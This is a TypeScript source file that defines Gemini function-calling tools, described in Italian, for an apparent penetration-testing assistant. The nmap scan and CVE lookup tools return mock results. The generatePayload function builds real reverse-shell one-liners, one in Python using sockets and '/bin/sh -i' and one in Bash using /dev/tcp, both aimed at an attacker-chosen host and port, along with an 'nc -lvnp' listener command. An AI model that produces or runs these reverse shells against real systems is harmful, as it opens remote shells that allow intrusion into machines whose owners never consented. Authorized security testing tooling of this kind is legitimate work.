import type { FunctionDeclaration, FunctionCall } from '@google/genai';
import { Type } from '@google/genai';
import type { ToolCallResult, NmapResult, CveDetails, Payload } from '../types';

export const securityTools: FunctionDeclaration[] = [
    {
        name: 'nmapScan',
        description: 'Esegue una scansione Nmap di base su un target. Utile per una rapida ricognizione.',
        parameters: {
            type: Type.OBJECT,
            properties: {
                target: {
                    type: Type.STRING,
                    description: 'L\'indirizzo IP o l\'hostname del target da scansionare.'
                },
                scanType: {
                    type: Type.STRING,
                    description: 'Il tipo di scansione, es. "TCP connect", "SYN stealth", "UDP".'
                }
            },
            required: ['target', 'scanType']
        }
    },
    {
        name: 'getCveDetails',
        description: 'Recupera informazioni di base su una specifica vulnerabilità tramite il suo ID CVE.',
        parameters: {
            type: Type.OBJECT,
            properties: {
                cveId: {
                    type: Type.STRING,
                    description: 'L\'ID della CVE, es. "CVE-2021-44228".'
                }
            },
            required: ['cveId']
        }
    },
    {
        name: 'generatePayload',
        description: 'Genera un semplice payload per uno scenario specifico, come un reverse shell.',
        parameters: {
            type: Type.OBJECT,
            properties: {
                type: {
                    type: Type.STRING,
                    description: 'Il tipo di payload, es. "reverse shell TCP".'
                },
                language: {
                    type: Type.STRING,
                    description: 'Il linguaggio di programmazione, es. "python", "bash".'
                },
                lhost: {
                    type: Type.STRING,
                    description: 'L\'IP dell\'attaccante (listening host).'
                },
                lport: {
                    type: Type.NUMBER,
                    description: 'La porta dell\'attaccante (listening port).'
                }
            },
            required: ['type', 'language', 'lhost', 'lport']
        }
    }
];


function executeNmapScan(args: { [key: string]: any }): NmapResult {
    const { target, scanType } = args;
    const command = `nmap ${scanType === 'SYN stealth' ? '-sS' : '-sT'} -T4 ${target}`;
    return {
        target,
        scanType,
        command,
        summary: `Scansione ${scanType} su ${target} completata. Trovate 3 porte aperte: 22 (SSH), 80 (HTTP), 443 (HTTPS).`
    };
}

function executeGetCveDetails(args: { [key: string]: any }): CveDetails {
    const { cveId } = args;
    // Mock data for a famous CVE
    if (cveId.toUpperCase() === 'CVE-2021-44228') {
        return {
            cveId: 'CVE-2021-44228',
            summary: 'Vulnerabilità di Remote Code Execution (RCE) in Apache Log4j 2, nota come "Log4Shell". Sfrutta il lookup JNDI per eseguire codice arbitrario.',
            cvssScore: 10.0,
            reference: 'https://nvd.nist.gov/vuln/detail/CVE-2021-44228'
        };
    }
    return {
        cveId,
        summary: 'Dettagli non trovati per questa CVE (funzionalità mock).',
        reference: 'https://cve.mitre.org/'
    };
}

function executeGeneratePayload(args: { [key: string]: any }): Payload {
    const { type, language, lhost, lport } = args;
    let code = '';
    let usage = `Listener: nc -lvnp ${lport}`;

    if (language === 'python') {
        code = `import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);`;
        usage = `Target: python -c '${code}'\n${usage}`;
    } else if (language === 'bash') {
        code = `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
        usage = `Target: ${code}\n${usage}`;
    } else {
        code = 'Linguaggio non supportato per questo payload (funzionalità mock).';
    }

    return { type, language, code, usage };
}


export function executeToolCall(fc: FunctionCall): ToolCallResult | null {
    const { name, args } = fc;

    switch (name) {
        case 'nmapScan':
            return { toolName: name, result: executeNmapScan(args) };
        case 'getCveDetails':
            return { toolName: name, result: executeGetCveDetails(args) };
        case 'generatePayload':
            return { toolName: name, result: executeGeneratePayload(args) };
        default:
            console.warn(`Unknown tool called: ${name}`);
            return null;
    }
}